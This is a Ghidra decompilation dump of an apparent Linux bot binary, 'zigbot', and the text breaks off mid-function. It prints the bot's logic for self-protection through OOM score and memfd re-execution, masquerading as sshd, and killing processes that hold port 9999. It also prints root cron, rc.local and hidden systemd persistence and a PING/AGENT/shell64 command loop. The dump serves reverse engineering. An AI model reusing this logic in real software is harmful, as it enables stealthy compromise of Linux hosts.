/*
 * Decompilato con Ghidra 11.4.3
 * Programma: zigbot_x86_64.bin
 * Architettura: x86:LE:64:default
 * Filtro funzioni: .*
 */

// Selezione automatica: 12 di 185 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- entry @ 01003520 ----

void processEntry entry(undefined8 param_1,undefined4 param_2)

{
  FUN_0100d771(FUN_010036f0,param_2,&stack0x00000008,FUN_01018157,FUN_0101815a,0);
  return;
}

// ---- FUN_010036f0 @ 010036f0 ----
undefined8 FUN_010036f0(uint param_1,long *param_2)

{
  bool bVar1;
  bool bVar2;
  bool bVar3;
  undefined2 uVar4;
  short sVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  uint uVar9;
  undefined4 uVar10;
  uint uVar11;
  long lVar12;
  long lVar13;
  undefined8 uVar14;
  undefined1 *puVar15;
  long lVar16;
  int *piVar17;
  ulong uVar18;
  long lVar19;
  byte bVar20;
  uint uVar21;
  ulong uVar22;
  uint uVar23;
  long lVar24;
  byte *pbVar25;
  ulong uVar26;
  undefined *puVar27;
  undefined4 uVar28;
  ulong uVar29;
  char *pcVar30;
  undefined4 *puVar31;
  undefined8 *puVar32;
  char *pcVar33;
  long lStack_16468;
  int *piStack_16450;
  undefined8 uStack_16448;
  undefined8 uStack_16440;
  undefined8 uStack_16438;
  undefined8 uStack_16430;
  undefined8 uStack_16428;
  undefined8 uStack_16420;
  undefined8 uStack_16418;
  undefined8 uStack_16410;
  undefined8 uStack_16408;
  undefined8 uStack_16400;
  undefined8 uStack_163f8;
  undefined8 uStack_163f0;
  undefined8 uStack_163e8;
  undefined8 uStack_163e0;
  undefined8 uStack_163d8;
  undefined8 uStack_163d0;
  undefined8 uStack_163c8;
  undefined8 uStack_163c0;
  undefined8 uStack_163b8;
  undefined8 uStack_163b0;
  undefined4 auStack_163a8 [3];
  undefined1 uStack_1639a;
  undefined8 uStack_16368;
  byte *apbStack_16360 [6];
  undefined8 uStack_16330;
  long lStack_16168;
  undefined1 auStack_16160 [248];
  short sStack_16068;
  int iStack_16064;
  undefined4 uStack_16060;
  uint uStack_1605c;
  uint uStack_16058;
  int iStack_16054;
  byte abStack_16040 [8200];
  undefined8 uStack_14038;
  undefined8 uStack_14030;
  uint uStack_14020;
  long lStack_14008;
  undefined4 local_4038;
  undefined4 local_4034;
  undefined8 local_4030;
  
  bVar2 = false;
  bVar3 = false;
  bVar1 = false;
  if (1 < (int)param_1) {
    bVar1 = false;
    uVar29 = 1;
    bVar3 = false;
    bVar2 = false;
    do {
      lVar12 = param_2[uVar29];
      iVar6 = FUN_01015b10(lVar12,"--selftest");
      if ((iVar6 == 0) || (iVar6 = FUN_01015b10(lVar12,&DAT_01000635), iVar6 == 0)) {
        FUN_01005bd0();
        return 0;
      }
      iVar6 = FUN_01015b10(lVar12,&DAT_010009db);
      if ((iVar6 == 0) || (iVar6 = FUN_01015b10(lVar12,"--foreground"), iVar6 == 0)) {
        bVar2 = true;
      }
      iVar6 = FUN_01015b10(lVar12,"--guard");
      if (iVar6 == 0) {
        bVar3 = true;
      }
      iVar6 = FUN_01015b10(lVar12,"--once");
      if (iVar6 == 0) {
        bVar1 = true;
      }
      uVar29 = uVar29 + 1;
    } while (param_1 != uVar29);
  }
  iVar6 = FUN_0100dc56("/proc/self/oom_score_adj",1);
  if (-1 < iVar6) {
    FUN_01018126(iVar6,"-1000",5);
    FUN_01017e5f(iVar6);
  }
  FUN_0100dd89(4,0);
  lVar12 = FUN_01018027("/proc/self/exe",&uStack_14038,0xfff);
  if (0 < lVar12) {
    *(undefined1 *)((long)&uStack_14038 + lVar12) = 0;
    lVar12 = FUN_01015de0(&uStack_14038,"/memfd:");
    if (lVar12 != 0) goto LAB_01003960;
  }
  uVar29 = FUN_0101098e();
  if (-1 < (long)uVar29) {
    lVar12 = FUN_01018027("/proc/self/exe",&local_4038,0xfff);
    if (0 < lVar12) {
      *(undefined1 *)((long)&local_4038 + lVar12) = 0;
      iVar6 = FUN_0100dc56(&local_4038,0);
      if (-1 < iVar6) {
        do {
          lVar12 = FUN_01017ff9(iVar6,&uStack_14038,0x10000);
          if (lVar12 < 1) {
            FUN_01017e5f(iVar6);
            FUN_0100d98a("MEMFD_SRC",&local_4038);
            FUN_01012d14(&lStack_16168,0x20,"%d",uVar29 & 0xffffffff);
            FUN_0100d98a("MEMFD_FD",&lStack_16168);
            FUN_0101129d(uVar29 & 0xffffffff,param_2,DAT_0102f958);
            goto LAB_01003958;
          }
          lVar13 = FUN_01018126(uVar29 & 0xffffffff,&uStack_14038,lVar12);
        } while (lVar13 == lVar12);
        FUN_01017e5f(iVar6);
      }
    }
LAB_01003958:
    FUN_01017e5f(uVar29 & 0xffffffff);
  }
LAB_01003960:
  FUN_01005bd0();
  lVar12 = FUN_01017f0a();
  if (lVar12 == 0) {
    DAT_0101a1c0 = 0;
  }
  if (bVar3) {
    FUN_0100dd89(0xf,"sshd: [guard]");
    iVar6 = FUN_0100dc56("/proc/self/oom_score_adj",1);
    if (-1 < iVar6) {
      FUN_01018126(iVar6,"-1000",5);
      FUN_01017e5f(iVar6);
    }
    iVar6 = FUN_0100dc56("/var/run/.g.lock",0x42,0x180);
    if ((-1 < iVar6) || (iVar6 = FUN_0100dc56("/tmp/.g.lock",0x42,0x180), -1 < iVar6)) {
      iVar7 = FUN_0100dd5d(iVar6);
      if (iVar7 == 0) {
        do {
          FUN_01006160();
          iVar6 = FUN_01011063(1,0);
          if (iVar6 < 0) {
LAB_01003e67:
            lVar12 = -0xc0;
            do {
              uVar14 = *(undefined8 *)(&UNK_01000e90 + lVar12);
              iVar6 = FUN_01012188(uVar14);
              if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
                FUN_01006380(uVar14);
                break;
              }
              lVar12 = lVar12 + 8;
            } while (lVar12 != 0);
          }
          else {
            uStack_14038 = 1;
            uStack_14030 = 0;
            FUN_01011006(iVar6,1,0x14,&uStack_14038,0x10);
            FUN_01011006(iVar6,1,0x15,&uStack_14038,0x10);
            local_4030 = 0;
            local_4038 = CONCAT22(local_4038._2_2_,2);
            local_4034 = FUN_01010cec(0x7f000001);
            uVar4 = FUN_01010cf1(0xea65);
            local_4038 = CONCAT22(uVar4,(undefined2)local_4038);
            iVar7 = FUN_01010c55(iVar6);
            FUN_01017e5f(iVar6);
            if (iVar7 != 0) goto LAB_01003e67;
          }
          FUN_01018079(0xf);
        } while( true );
      }
      FUN_01017e5f(iVar6);
    }
  }
  else {
    if (!bVar1) {
      FUN_0100dd89(0xf,&DAT_01000aa6);
      if (((param_2 != (long *)0x0) && (lVar12 = *param_2, lVar12 != 0)) &&
         (uVar29 = FUN_01015b50(lVar12), 0xb < uVar29)) {
        FUN_010035c4(lVar12,0,uVar29);
        puVar32 = (undefined8 *)*param_2;
        *puVar32 = 0x6d5b203a64687373;
        *(undefined8 *)((long)puVar32 + 5) = 0x5d6e69616d5b20;
      }
      uStack_163c8 = 0xffff;
      uStack_163c0 = 0xffff;
      FUN_010106ba(&uStack_163c8);
      if ((!bVar2) && (iVar6 = FUN_010062c0(), iVar6 != 0)) {
        iVar6 = FUN_01006410();
        if (iVar6 < 0) {
          FUN_01018079(2);
          iVar6 = FUN_01006410();
          if (iVar6 < 0) {
            FUN_01018079(2);
            iVar6 = FUN_01006410();
            if (iVar6 < 0) {
              FUN_01018079(2);
              return 0;
            }
          }
        }
        FUN_01017e5f(iVar6);
      }
      bVar20 = 1;
      lVar12 = 0;
      uVar29 = 0;
      do {
        lVar12 = FUN_01012652((&PTR_s__proc_net_tcp_01000f50)[lVar12],&DAT_01000670);
        if (lVar12 != 0) {
          lVar13 = FUN_0101241b(&local_4038,lVar12);
          if (lVar13 != 0) {
            while ((lVar13 = FUN_0101241b(&local_4038,lVar12), lVar13 != 0 &&
                   (iVar6 = (int)uVar29, iVar6 < 0x40))) {
              FUN_01012d14(&lStack_16168,0x200,&DAT_0100066d,&local_4038);
              lVar13 = FUN_010162d0(&lStack_16168,&DAT_01000dbf);
              if (lVar13 != 0) {
                iVar7 = 0;
                lVar19 = 0;
                lVar16 = 0;
                do {
                  lVar24 = lVar13;
                  if ((iVar7 != 2) && (lVar24 = lVar16, iVar7 == 9)) {
                    lVar19 = lVar13;
                  }
                  iVar7 = iVar7 + 1;
                  lVar13 = FUN_010162d0(0,&DAT_01000dbf);
                  lVar16 = lVar24;
                } while (lVar13 != 0);
                if ((((lVar24 != 0) && (lVar19 != 0)) &&
                    (lVar13 = FUN_01015930(lVar24,0x3a), lVar13 != 0)) &&
                   (lVar13 = FUN_01015580(lVar13 + 1), lVar13 == 9999)) {
                  uVar14 = FUN_01015054(lVar19);
                  uVar29 = (ulong)(iVar6 + 1);
                  (&uStack_14038)[iVar6] = uVar14;
                }
              }
            }
          }
          FUN_01012249(lVar12);
        }
        iVar6 = (int)uVar29;
        lVar12 = 1;
        bVar1 = (bool)(bVar20 & iVar6 < 0x40);
        bVar20 = 0;
      } while (bVar1);
      if ((iVar6 != 0) && (lVar12 = FUN_0100d356("/proc"), lVar12 != 0)) {
LAB_01004110:
        lVar13 = FUN_0100d39e(lVar12);
        if (lVar13 != 0) {
          if (((*(byte *)(lVar13 + 0x13) - 0x30 < 10) &&
              (iVar7 = FUN_01014ff9(lVar13 + 0x13), 1 < iVar7)) &&
             ((iVar8 = FUN_01017fb6(), iVar8 != iVar7 && (iVar8 = FUN_01017fbe(), iVar8 != iVar7))))
          {
            uStack_16418 = 0;
            uStack_16410 = 0;
            uStack_16428 = 0;
            uStack_16420 = 0;
            uStack_16438 = 0;
            uStack_16430 = 0;
            uStack_16448 = 0;
            uStack_16440 = 0;
            FUN_01012d14(&uStack_16368,0x40,"/proc/%d/comm",iVar7);
            iVar8 = FUN_0100dc56(&uStack_16368,0);
            if (-1 < iVar8) {
              uVar9 = FUN_01017ff9(iVar8,&uStack_16448,0x3f);
              FUN_01017e5f(iVar8);
              if (0 < (int)uVar9) {
                *(undefined1 *)((long)&uStack_16448 + (ulong)uVar9) = 0;
                puVar15 = (undefined1 *)FUN_01015930(&uStack_16448);
                if (puVar15 != (undefined1 *)0x0) {
                  *puVar15 = 0;
                }
                iVar8 = (int)uStack_16448;
                if (((((uStack_16448._2_1_ == '\0' && (short)uStack_16448 == 0x6873) ||
                      (uStack_16448._4_1_ == '\0' && iVar8 == 0x6c727563)) ||
                     (uStack_16448._4_1_ == '\0' && iVar8 == 0x74656777)) ||
                    ((uStack_16448 == 0x786f6279737562 || (iVar8 == 0x687361)))) ||
                   (uStack_16448._4_1_ == '\0' && iVar8 == 0x68736164)) goto LAB_01004110;
              }
            }
            FUN_01012d14(auStack_163a8,0x40,"/proc/%d/fd",iVar7);
            lVar13 = FUN_0100d356(auStack_163a8);
            if (lVar13 != 0) {
              bVar1 = false;
              do {
                lVar16 = FUN_0100d39e(lVar13);
                if ((bVar1) || (lVar16 == 0)) goto LAB_0100437c;
                bVar1 = false;
                if (*(char *)(lVar16 + 0x13) != '.') {
                  bVar1 = false;
                  FUN_01012d14(&local_4038,0x200,&DAT_0100066a,auStack_163a8,lVar16 + 0x13);
                  lVar16 = FUN_01018027(&local_4038,&lStack_16168,0x7f);
                  if (((0 < lVar16) &&
                      (auStack_16160[lVar16 + -8] = 0, lStack_16168 == 0x5b3a74656b636f73)) &&
                     (lVar16 = FUN_01015054(auStack_16160), 0 < iVar6)) {
                    uVar22 = 0;
                    do {
                      if ((&uStack_14038)[uVar22] == lVar16) {
                        bVar1 = true;
                        break;
                      }
                      uVar22 = uVar22 + 1;
                    } while (uVar29 != uVar22);
                  }
                }
              } while( true );
            }
          }
          goto LAB_01004110;
        }
        FUN_0100d341(lVar12);
      }
      FUN_01007130();
      iVar6 = FUN_01007930();
      if (iVar6 != 0) {
        FUN_01007130();
        FUN_01007930();
      }
      do {
        iVar6 = FUN_01011063(1,0);
        if (-1 < iVar6) {
          local_4038 = 1;
          FUN_01011006(iVar6,1,2,&local_4038,4);
          uStack_14030 = 0;
          uStack_14038 = CONCAT62(uStack_14038._2_6_,2);
          uVar10 = FUN_01010cec(0x7f000001);
          uStack_14038 = CONCAT44(uVar10,(undefined4)uStack_14038);
          uVar4 = FUN_01010cf1(0xea65);
          uStack_14038._0_4_ = CONCAT22(uVar4,(undefined2)uStack_14038);
          iVar7 = FUN_01010c20(iVar6);
          if ((-1 < iVar7) && (iVar7 = FUN_01010d8f(iVar6), -1 < iVar7)) {
            uVar9 = FUN_0100db87(iVar6,1,0);
            if (-1 < (int)uVar9) {
              FUN_0100db87(iVar6,2,uVar9 | 1);
            }
            DAT_0101a170 = iVar6;
            FUN_01006160();
            iVar6 = FUN_01017fc6();
            if ((iVar6 == 0) && (iVar6 = FUN_01017fc6(), iVar6 == 0)) {
              lVar12 = -0x60;
              do {
                uVar14 = *(undefined8 *)(&UNK_01000f00 + lVar12);
                FUN_01012d14(&uStack_14038,0x200,"@reboot %s --guard >/dev/null 2>&1\n",uVar14);
                FUN_01012d14(&local_4038,0x200,"* * * * * %s --once >/dev/null 2>&1\n",uVar14);
                FUN_01012d14(&lStack_16168,0x200,"%s --guard >/dev/null 2>&1 &\n",uVar14);
                FUN_01012d14(&uStack_16368,0x200,"%s --guard",uVar14);
                FUN_01007b90("/var/spool/cron/crontabs/root",&uStack_14038,&uStack_16368);
                FUN_01007b90("/var/spool/cron/crontabs/root",&local_4038,&uStack_16368);
                FUN_01007b90("/var/spool/cron/root",&uStack_14038,&uStack_16368);
                FUN_01007b90("/var/spool/cron/root",&local_4038,&uStack_16368);
                FUN_01007b90("/etc/rc.local",&lStack_16168,&uStack_16368);
                FUN_01007b90("/etc/rc.d/rc.local",&lStack_16168,&uStack_16368);
                FUN_01007b90("/etc/init.d/boot.local",&lStack_16168,&uStack_16368);
                lVar12 = lVar12 + 8;
              } while (lVar12 != 0);
              iVar6 = FUN_01012188("/etc/systemd/system/.g.service",&local_4038);
              if (iVar6 != 0) {
                iVar6 = FUN_01012188("/etc/.g",&uStack_14038);
                if (((iVar6 != 0) || ((uStack_14020 & 0xf000) != 0x8000)) ||
                   (pcVar30 = "/etc/.g", lStack_14008 < 1)) {
                  pcVar30 = "/usr/bin/.g";
                }
                iVar6 = FUN_01012188(pcVar30,&uStack_14038);
                if (((iVar6 != 0) || ((uStack_14020 & 0xf000) != 0x8000)) || (lStack_14008 < 1)) {
                  pcVar30 = "/opt/.g";
                }
                iVar6 = FUN_01012188(pcVar30,&uStack_14038);
                if (((iVar6 != 0) || ((uStack_14020 & 0xf000) != 0x8000)) || (lStack_14008 < 1)) {
                  pcVar30 = "/var/.g";
                }
                FUN_01012188(pcVar30,&uStack_14038);
                lVar12 = FUN_01012652("/etc/systemd/system/.g.service",&DAT_01000582);
                if (lVar12 != 0) {
                  FUN_01012b04(lVar12);
                  FUN_01012249(lVar12);
                }
              }
            }
            iVar6 = FUN_01012188("/dev/shm/.g",&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380("/dev/shm/.g","--guard");
            }
            iVar6 = FUN_01012188("/tmp/.g",&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380("/tmp/.g","--guard");
            }
            iVar6 = FUN_01012188(&DAT_0100098c,&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380(&DAT_0100098c,"--guard");
            }
            iVar6 = FUN_01012188("/etc/.g",&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380("/etc/.g","--guard");
            }
            iVar6 = FUN_01012188(&DAT_010009a4,&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380(&DAT_010009a4,"--guard");
            }
            iVar6 = FUN_01012188("/bin/.g",&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380("/bin/.g","--guard");
            }
            iVar6 = FUN_01012188("/opt/.g",&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380("/opt/.g","--guard");
            }
            iVar6 = FUN_01012188("/var/.g",&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380("/var/.g","--guard");
            }
            iVar6 = FUN_01012188("/root/.g",&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380("/root/.g","--guard");
            }
            iVar6 = FUN_01012188("/usr/lib/.cache/.g",&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380("/usr/lib/.cache/.g","--guard");
            }
            iVar6 = FUN_01012188("/run/.g",&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380("/run/.g","--guard");
            }
            iVar6 = FUN_01012188(&DAT_01000998,&uStack_14038);
            if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
              FUN_01006380(&DAT_01000998,"--guard");
            }
            if (((!bVar2) && (lVar12 = FUN_0100d888("INVOCATION_ID"), lVar12 == 0)) &&
               (iVar6 = FUN_01007c30(param_2), iVar6 != 0)) {
              return 1;
            }
            FUN_01012114(2,FUN_01007e10);
            FUN_01012114(0xf,FUN_01007e10);
            FUN_01012114(0xd,1);
            FUN_01012114(1,1);
            FUN_01012114(0x11,1);
            if ((-1 < DAT_0101a170) &&
               (iVar6 = FUN_010169d7(&uStack_14038,0,FUN_01007e30,0), iVar6 == 0)) {
              FUN_0101716a(uStack_14038);
            }
            while (DAT_0101f264 == 0) {
              while (uVar9 = FUN_01006410(), -1 < (int)uVar9) {
                lVar12 = FUN_01017d94();
                lStack_16468 = FUN_01017d94();
                piStack_16450 = (int *)FUN_0100de70(1,8);
                if (piStack_16450 == (int *)0x0) {
LAB_010049ae:
                  piStack_16450 = (int *)0x0;
                  if (DAT_0101b1c0 != '\0') goto LAB_010049be;
LAB_01004a20:
                  uVar29 = 0;
                }
                else {
                  iVar6 = FUN_01017e9a(uVar9);
                  *piStack_16450 = iVar6;
                  if (iVar6 < 0) {
LAB_010049a6:
                    thunk_FUN_0100e100(piStack_16450);
                    goto LAB_010049ae;
                  }
                  iVar6 = FUN_010169d7(&uStack_14038,0,FUN_01007e80,piStack_16450);
                  if (iVar6 != 0) {
                    FUN_01017e5f(*piStack_16450);
                    goto LAB_010049a6;
                  }
                  FUN_0101716a(uStack_14038);
                  if (DAT_0101b1c0 == '\0') goto LAB_01004a20;
LAB_010049be:
                  uVar29 = FUN_01015b50(&DAT_0101b1c0);
                  if (0x7ffe < uVar29) {
                    uVar29 = 0x7fff;
                  }
                  FUN_01003568(&DAT_01021390,&DAT_0101b1c0,uVar29);
                  (&DAT_01021390)[uVar29] = 0;
                  DAT_0101b1c0 = '\0';
                }
                uVar22 = 1L << ((byte)uVar9 & 0x3f);
                if (DAT_0101f264 == 0) {
                  bVar1 = false;
                  do {
                    uStack_16448 = 0;
                    uStack_16440 = 0;
                    uStack_16438 = 0;
                    uStack_16430 = 0;
                    uStack_16428 = 0;
                    uStack_16420 = 0;
                    uStack_16418 = 0;
                    uStack_16410 = 0;
                    uStack_16408 = 0;
                    uStack_16400 = 0;
                    uStack_163f8 = 0;
                    uStack_163f0 = 0;
                    uStack_163e8 = 0;
                    uStack_163e0 = 0;
                    uStack_163d8 = 0;
                    uStack_163d0 = 0;
                    (&uStack_16448)[uVar9 >> 6] = (&uStack_16448)[uVar9 >> 6] | uVar22;
                    uStack_163b8 = 1;
                    uStack_163b0 = 0;
                    iVar6 = FUN_01011e30(uVar9 + 1,&uStack_16448,0,&uStack_163b8);
                    if (iVar6 < 0) {
                      piVar17 = (int *)FUN_0100db18();
                      if (*piVar17 != 4) break;
                    }
                    else if ((iVar6 != 0) && (((&uStack_16448)[uVar9 >> 6] & uVar22) != 0)) {
                      lVar13 = FUN_01010dd2(uVar9,&local_4038,0x3fff);
                      if (lVar13 < 1) break;
                      lVar12 = FUN_01017d94();
                      uVar18 = 0;
                      if (0xffffffffffff7fff < (uVar29 + lVar13) - 0x7fff) {
                        uVar18 = uVar29;
                      }
                      pcVar30 = &DAT_01021390;
                      FUN_01003568(&DAT_01021390 + uVar18,&local_4038,lVar13);
                      (&DAT_01021390)[lVar13 + uVar18] = 0;
LAB_01004bdd:
                      puVar15 = (undefined1 *)FUN_01015930(pcVar30,10);
                      if (puVar15 != (undefined1 *)0x0) {
                        *puVar15 = 0;
                        for (pcVar33 = pcVar30; (*pcVar33 == ' ' || (*pcVar33 == '\t'));
                            pcVar33 = pcVar33 + 1) {
                        }
                        for (lVar13 = FUN_01015b50(pcVar33); bVar3 = bVar1, lVar13 != 0;
                            lVar13 = lVar13 + -1) {
                          if ((pcVar33[lVar13 + -1] != ' ') && (pcVar33[lVar13 + -1] != '\r')) {
                            iVar6 = FUN_010158b0(pcVar33,&DAT_01000b2e);
                            if ((iVar6 == 0) ||
                               (iVar6 = FUN_01015c30(pcVar33,"PING ",5), iVar6 == 0)) {
                              iVar6 = FUN_01012d14(&uStack_14038,0xc0,"PONG %s\n",&DAT_0101f1c0);
                              FUN_01017355(&DAT_01029390);
                              if (iVar6 == 0) goto LAB_01004e3f;
                              uVar29 = 0;
                              goto LAB_01004e08;
                            }
                            iVar6 = FUN_01015c30(pcVar33,&DAT_01000b29,4);
                            bVar3 = true;
                            if ((iVar6 != 0) &&
                               (iVar6 = FUN_01015c30(pcVar33,"WELCOME",7), iVar6 != 0)) {
                              FUN_010035c4(&lStack_16168,0,0x2128);
                              FUN_01012d14(&uStack_14038,0x4000,&DAT_0100066d,pcVar33);
                              lVar13 = FUN_010162d0(&uStack_14038," ");
                              bVar3 = bVar1;
                              if (lVar13 != 0) {
                                uVar29 = 0;
                                goto LAB_01004d10;
                              }
                            }
                            break;
                          }
                          pcVar33[lVar13 + -1] = '\0';
                        }
                        goto LAB_01004bd3;
                      }
LAB_010057f1:
                      uVar29 = FUN_01015b50(pcVar30);
                      FUN_0100359c(&DAT_01021390,pcVar30,uVar29);
                      (&DAT_01021390)[uVar29] = 0;
                      if (puVar15 != (undefined1 *)0x0) break;
                    }
                    lVar13 = FUN_01017d94();
                    lVar16 = 0x3c;
                    if ((!bVar1) && (lVar16 = 0x78, 0x13 < lVar13 - lStack_16468)) {
                      iVar6 = FUN_01012d14(&uStack_14038,0x100,"AGENT %s %s %s\n",&DAT_0101f1c0,
                                           s_unknown_0101a180,"7.5Pro");
                      FUN_01017355(&DAT_01029390);
                      if (iVar6 != 0) {
                        uVar18 = 0;
                        do {
                          lVar19 = FUN_01010e32(uVar9,(long)&uStack_14038 + uVar18,
                                                (long)iVar6 - uVar18,0x4000);
                          if (lVar19 < 1) {
                            if ((-1 < lVar19) || (piVar17 = (int *)FUN_0100db18(), *piVar17 != 4)) {
                              FUN_01017719(&DAT_01029390);
                              goto LAB_01004a3b;
                            }
                          }
                          else {
                            uVar18 = uVar18 + lVar19;
                          }
                        } while (uVar18 < (ulong)(long)iVar6);
                      }
                      FUN_01017719(&DAT_01029390);
                      lStack_16468 = lVar13;
                    }
                    if (lVar16 < lVar13 - lVar12) break;
                    if (((DAT_0101f380 != 0) && (DAT_0101f370 != 0)) &&
                       ((long)(ulong)DAT_0101f370 <= lVar13 - DAT_0101f388)) {
                      FUN_01008070();
                    }
                  } while (DAT_0101f264 == 0);
                }
LAB_01004a3b:
                if (piStack_16450 != (int *)0x0) {
                  piStack_16450[1] = 1;
                }
                FUN_01008070();
                FUN_01017e5f(uVar9);
                if (DAT_0101f264 != 0) goto LAB_01004901;
              }
              FUN_01018079(2);
            }
LAB_01004901:
            FUN_01008070();
            if (-1 < DAT_0101a170) {
              FUN_01017e5f();
              return 0;
            }
            return 0;
          }
          FUN_01017e5f(iVar6);
        }
        FUN_01007130();
        FUN_01018079(1);
      } while( true );
    }
    FUN_01006160();
    iVar6 = FUN_010062c0();
    if (iVar6 == 0) {
      lVar12 = -0xc0;
      do {
        uVar14 = *(undefined8 *)(&UNK_01000e90 + lVar12);
        iVar6 = FUN_01012188(uVar14,&uStack_14038);
        if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
          FUN_01006380(uVar14,0);
          break;
        }
        lVar12 = lVar12 + 8;
      } while (lVar12 != 0);
    }
    iVar6 = FUN_01012188("/dev/shm/.g",&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380("/dev/shm/.g","--guard");
    }
    iVar6 = FUN_01012188("/tmp/.g",&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380("/tmp/.g","--guard");
    }
    iVar6 = FUN_01012188(&DAT_0100098c,&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380(&DAT_0100098c,"--guard");
    }
    iVar6 = FUN_01012188("/etc/.g",&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380("/etc/.g","--guard");
    }
    iVar6 = FUN_01012188(&DAT_010009a4,&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380(&DAT_010009a4,"--guard");
    }
    iVar6 = FUN_01012188("/bin/.g",&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380("/bin/.g","--guard");
    }
    iVar6 = FUN_01012188("/opt/.g",&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380("/opt/.g","--guard");
    }
    iVar6 = FUN_01012188("/var/.g",&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380("/var/.g","--guard");
    }
    iVar6 = FUN_01012188("/root/.g",&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380("/root/.g","--guard");
    }
    iVar6 = FUN_01012188("/usr/lib/.cache/.g",&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380("/usr/lib/.cache/.g","--guard");
    }
    iVar6 = FUN_01012188("/run/.g",&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380("/run/.g","--guard");
    }
    iVar6 = FUN_01012188(&DAT_01000998,&uStack_14038);
    if (((iVar6 == 0) && ((uStack_14020 & 0xf000) == 0x8000)) && (0 < lStack_14008)) {
      FUN_01006380(&DAT_01000998,"--guard");
    }
  }
  return 0;
LAB_0100437c:
  FUN_0100d341(lVar13);
  if ((bVar1) &&
     ((iVar8 = FUN_01017fb6(), iVar8 != iVar7 && (iVar8 = FUN_01017fbe(), iVar8 != iVar7)))) {
    FUN_01011eea(iVar7);
  }
  goto LAB_01004110;
LAB_01004e08:
  do {
    lVar13 = FUN_01010e32(uVar9,(long)&uStack_14038 + uVar29,(long)iVar6 - uVar29,0x4000);
    if (lVar13 < 1) {
      if ((-1 < lVar13) || (piVar17 = (int *)FUN_0100db18(), *piVar17 != 4)) {
        FUN_01017719(&DAT_01029390);
        goto LAB_010057f1;
      }
    }
    else {
      uVar29 = uVar29 + lVar13;
    }
  } while (uVar29 < (ulong)(long)iVar6);
LAB_01004e3f:
  FUN_01017719(&DAT_01029390);
  bVar3 = true;
  goto LAB_01004bd3;
  while (uVar29 = uVar18 + 1, lVar13 != 0) {
LAB_01004d10:
    uVar18 = uVar29;
    (&uStack_16368)[uVar18] = lVar13;
    lVar13 = FUN_010162d0(0," ");
    if (0xe < uVar18) break;
  }
  uVar14 = CONCAT44(uStack_16368._4_4_,(undefined4)uStack_16368);
  iVar6 = FUN_01015b10(uVar14,&DAT_01000672);
  if (iVar6 == 0) {
    FUN_01008070();
    goto LAB_01004bd3;
  }
  iVar6 = FUN_010158b0(uVar14,&DAT_0100096e);
  if (iVar6 == 0) goto LAB_01004bd3;
  iVar6 = FUN_01015b10(uVar14,"shell64");
  uVar23 = (uint)(uVar18 + 1);
  if ((uVar23 != 1) && (iVar6 == 0)) {
    iStack_16054 = 7;
    uStack_1605c = 1;
    uVar23 = 0;
    uVar29 = 0;
    bVar20 = *apbStack_16360[0];
    iVar6 = -8;
    pbVar25 = apbStack_16360[0];
joined_r0x01004db3:
    if (bVar20 != 0) {
      do {
        uVar11 = (uint)bVar20;
        if (uVar11 == 0x3d) break;
        uVar21 = uVar11 - 0x41;
        if (uVar21 < 0x1a) {
LAB_01004ec0:
          uVar23 = uVar23 << 6 | uVar21;
          if (iVar6 < -6) goto LAB_01004e54;
          if (uVar29 < 0x1fff) {
            abStack_16040[uVar29] = (byte)(uVar23 >> ((byte)(iVar6 + 6) & 0x1f));
            uVar29 = uVar29 + 1;
          }
          iVar6 = iVar6 + -2;
        }
        else {
